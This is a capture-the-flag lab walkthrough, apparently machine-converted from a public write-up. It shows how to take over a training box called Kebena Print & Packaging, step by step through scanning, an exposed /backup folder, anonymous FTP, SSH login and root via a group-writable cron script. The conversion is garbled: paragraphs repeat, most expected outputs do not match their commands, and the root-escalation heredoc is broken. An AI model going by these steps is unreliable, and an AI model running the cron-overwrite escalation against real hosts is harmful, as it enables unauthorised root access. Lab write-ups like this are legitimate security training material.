# Kebena Print & Packaging PLC — Walkthrough

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4451FA37E5BAC312`
> Repository: Nate-br/ethiopian-ctf-writeups
> Original path: BunaByte/misc/Kebena Print & Packaging — Boot2Root.md
> Source: https://github.com/Nate-br/ethiopian-ctf-writeups/blob/d4d7fb1eb4726f6088db6b8db57db8802e6d1712/BunaByte/misc/Kebena%20Print%20&%20Packaging%20—%20Boot2Root.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** BunaByte
**Difficulty:** 

## Description

The config is WireGuard, not OpenVPN. Note: my first copy was stale. wg show said 0 B received and there was no handshake line at all, so the lab server was ignoring my key. I re-downloaded the config from the lab portal, brought it up again, and the handshake appeared. Check received is not zero before you continue.

## Concept

The config is WireGuard, not OpenVPN. Note: my first copy was stale. wg show said 0 B received and there was no handshake line at all, so the lab server was ignoring my key. I re-downloaded the config from the lab portal, brought it up again, and the handshake appeared. Check received is not zero before you continue.

## Objective

Reproduce the documented solution for Kebena Print & Packaging PLC — Walkthrough and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Step 1 — Connect the VPN
- Step 2 — Port scan
- Step 3 — Look at the website
- Step 3 — Look at the website (command 2)

## Tools

nmap, gobuster, curl, file

## Phases

### analysis: Step 1 — Connect the VPN

The config is WireGuard, not OpenVPN. Note: my first copy was stale. wg show said 0 B received and there was no handshake line at all, so the lab server was ignoring my key. I re-downloaded the config from the lab portal, brought it up again, and the handshake appeared. Check received is not zero before you continue.

```bash
sudo cp ~/Downloads/buna-lab.conf /etc/wireguard/buna-lab.conf
sudo wg-quick up buna-lab
sudo wg show buna-lab
```

**Expected:** ping -c 2 {target_ip}        # works once the tunnel is live

### recon: Step 2 — Port scan

Result: Three ports. The task said something from before the migration was still running — FTP with no real reason to be there is the suspect. Later the whole web tree was swept with gobuster (57,012 requests, scans/web_gobuster.txt). It found only the same three things the manual check found: /backup, /index.html, /robots.txt. Nothing was hidden.

```bash
nmap -Pn -p- -T4 --min-rate 1200 --max-retries 1 {target_ip}
```

**Expected:** PORT   STATE SERVICE
21/tcp open  ftp
22/tcp open  ssh
80/tcp open  http

### analysis: Step 3 — Look at the website

Static nginx page. It says "Intranet and file services are available inside the office network." robots.txt is not a secret-hider — it is a signpost. It named the folder I should look at. Directory listing was on. Two files: README.txt and web.config.bak. Password found. This is the leftover from the migration.

```bash
curl -i http://{target_ip}/
```

**Expected:** User-agent: *
Disallow: /backup/

### analysis: Step 3 — Look at the website (command 2)

Static nginx page. It says "Intranet and file services are available inside the office network." robots.txt is not a secret-hider — it is a signpost. It named the folder I should look at. Directory listing was on. Two files: README.txt and web.config.bak. Password found. This is the leftover from the migration.

```bash
curl http://{target_ip}/robots.txt
```

**Expected:** User-agent: *
Disallow: /backup/

### analysis: Step 3 — Look at the website (command 3)

Static nginx page. It says "Intranet and file services are available inside the office network." robots.txt is not a secret-hider — it is a signpost. It named the folder I should look at. Directory listing was on. Two files: README.txt and web.config.bak. Password found. This is the leftover from the migration.

```bash
curl -s http://{target_ip}/backup/
```

**Expected:** User-agent: *
Disallow: /backup/

### analysis: Step 4 — Anonymous FTP

The handover note confirms the /backup path (this is what the user flag name refers to) and names the sysadmin.

```bash
curl -s --list-only -u anonymous:anonymous ftp://{target_ip}/
# pub

curl -s -u anonymous:anonymous ftp://{target_ip}/pub/handover-notes.txt
```

**Expected:** - Old site backups are still in /backup on the web server until the
  migration is done. Please remove afterwards.
- Day-to-day sysadmin: tsegaye

### flag_recovery: Step 5 — SSH in and grab user.txt

user flag done.

```bash
ssh tsegaye@{target_ip}        # password: <REDACTED_SECRET>
```

**Expected:** id
uid=1000(tsegaye) gid=1000(tsegaye)

cat ~/user.txt
[REDACTED]

### analysis: Step 6 — Find the root path

That is the whole bug. A root cron job runs that script every minute, and the script is group-writable by tsegaye — so I can write what root will run. sudo does not exist on the box, SUID list was all stock (passwd, mount, su, ...), and there were no file capabilities. The cron script was the way.

```bash
ls -la ~/notes; cat ~/notes/todo.txt
```

**Expected:** TODO: move the nightly cleanup to the new scheduler.
Script lives in /opt/maintenance, runs every minute for now.

### analysis: Step 6 — Find the root path (command 2)

That is the whole bug. A root cron job runs that script every minute, and the script is group-writable by tsegaye — so I can write what root will run. sudo does not exist on the box, SUID list was all stock (passwd, mount, su, ...), and there were no file capabilities. The cron script was the way.

```bash
cat /etc/cron.d/kebena-cleanup
* * * * * root /bin/bash /opt/maintenance/cleanup.sh
```

**Expected:** TODO: move the nightly cleanup to the new scheduler.
Script lives in /opt/maintenance, runs every minute for now.

### analysis: Step 6 — Find the root path (command 3)

That is the whole bug. A root cron job runs that script every minute, and the script is group-writable by tsegaye — so I can write what root will run. sudo does not exist on the box, SUID list was all stock (passwd, mount, su, ...), and there were no file capabilities. The cron script was the way.

```bash
ls -la /opt/maintenance/
-rwxrwxr-x 1 root tsegaye 97 cleanup.sh
```

**Expected:** TODO: move the nightly cleanup to the new scheduler.
Script lives in /opt/maintenance, runs every minute for now.

### privilege_escalation: Step 7 — Become root

Overwrite the script (I kept a copy of the original first): Wait up to a minute, then: root flag done. I then restored the original cleanup.sh so the box was left as found.

```bash
cat > /opt/maintenance/cleanup.sh /dev/null
( id; echo '--- /root/root.txt ---'; cat /root/root.txt ) > /tmp/root_kebena.txt 2>&1
chmod 666 /tmp/root_kebena.txt 2>/dev/null
EOF
```

### privilege_escalation: Step 7 — Become root (command 2)

Overwrite the script (I kept a copy of the original first): Wait up to a minute, then: root flag done. I then restored the original cleanup.sh so the box was left as found.

```bash
cat /tmp/root_kebena.txt
uid=0(root) gid=0(root) groups=0(root)
--- /root/root.txt ---
[REDACTED]
```

## Source

- Repository: `Nate-br/ethiopian-ctf-writeups`
- Path: `BunaByte/misc/Kebena Print & Packaging — Boot2Root.md`
- Commit: `d4d7fb1eb4726f6088db6b8db57db8802e6d1712`
- URL: https://github.com/Nate-br/ethiopian-ctf-writeups/blob/d4d7fb1eb4726f6088db6b8db57db8802e6d1712/BunaByte/misc/Kebena%20Print%20&%20Packaging%20—%20Boot2Root.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
